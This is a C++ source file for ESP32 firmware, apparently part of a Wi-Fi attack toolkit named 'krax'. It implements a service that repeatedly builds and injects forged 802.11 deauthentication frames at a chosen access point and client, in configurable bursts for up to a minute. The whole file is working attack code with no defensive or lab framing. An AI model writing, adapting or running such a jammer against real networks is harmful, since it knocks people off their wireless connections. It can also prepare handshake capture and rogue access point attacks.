#include "WifiDeauthService.hpp"
#include "WifiRawRadio.hpp"
#include "core/WifiDeauthFrame.hpp"
#include <Arduino.h>
#include <esp_wifi.h>
#include <freertos/FreeRTOS.h>
#include <freertos/semphr.h>
#include <freertos/task.h>
#include <cstring>

namespace krax {

bool WifiDeauthService::start(NetService& net, const WifiDeauthConfig& config) {
    if (run_ || task_ || radio_ || config.channel < 1 || config.channel > 13 ||
        config.burst < 1 || config.burst > 10 || config.intervalMs < 100 ||
        config.intervalMs > 5000 || config.durationSec < 1 || config.durationSec > 60) return false;
    config_ = config;
    net_ = &net;
    auto* radio = new WifiRawRadio(net);
    if (!radio || !radio->acquire(config.channel)) {
        delete radio;
        net_ = nullptr;
        return false;
    }
    radio_ = radio;
    txOk_ = txFailed_ = 0;
    doneSemBuf_ = new StaticSemaphore_t{};
    doneSem_ = xSemaphoreCreateBinaryStatic(static_cast<StaticSemaphore_t*>(doneSemBuf_));
    run_ = true;
    if (xTaskCreatePinnedToCore(taskLoop, "deauth", 3072, this, 5,
                                reinterpret_cast<TaskHandle_t*>(&task_), 1) != pdPASS) {
        run_ = false;
        task_ = nullptr;
        stop();
        return false;
    }
    return true;
}

void WifiDeauthService::stop() {
    run_ = false;
    if (task_) {
        if (doneSem_) xSemaphoreTake(static_cast<SemaphoreHandle_t>(doneSem_), pdMS_TO_TICKS(1200));
        task_ = nullptr;
    }
    delete static_cast<WifiRawRadio*>(radio_);
    radio_ = nullptr;
    delete static_cast<StaticSemaphore_t*>(doneSemBuf_);
    doneSemBuf_ = nullptr;
    doneSem_ = nullptr;
    net_ = nullptr;
}

WifiDeauthStats WifiDeauthService::stats() const {
    return WifiDeauthStats{txOk_, txFailed_, run_};
}

void WifiDeauthService::taskLoop(void* arg) {
    auto* self = static_cast<WifiDeauthService*>(arg);
    uint16_t sequence = 0;
    uint8_t frame[26]{};
    const uint32_t untilMs = millis() + self->config_.durationSec * 1000u;
    while (self->run_ && static_cast<int32_t>(millis() - untilMs) < 0) {
        for (uint8_t i = 0; i < self->config_.burst && self->run_; ++i) {
            const size_t len = wifi::buildDeauth(frame, sizeof(frame), self->config_.bssid,
                                                 self->config_.client, sequence++, 7);
            esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
            if (rc == ESP_ERR_NO_MEM || rc == ESP_ERR_WIFI_WOULD_BLOCK) {
                vTaskDelay(1);
                rc = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
            }
            if (rc == ESP_OK) ++self->txOk_;
            else ++self->txFailed_;
            vTaskDelay(pdMS_TO_TICKS(2));
        }
        vTaskDelay(pdMS_TO_TICKS(self->config_.intervalMs));
    }
    self->run_ = false;
    self->task_ = nullptr;
    xSemaphoreGive(static_cast<SemaphoreHandle_t>(self->doneSem_));
    vTaskDelete(nullptr);
}

} // namespace krax
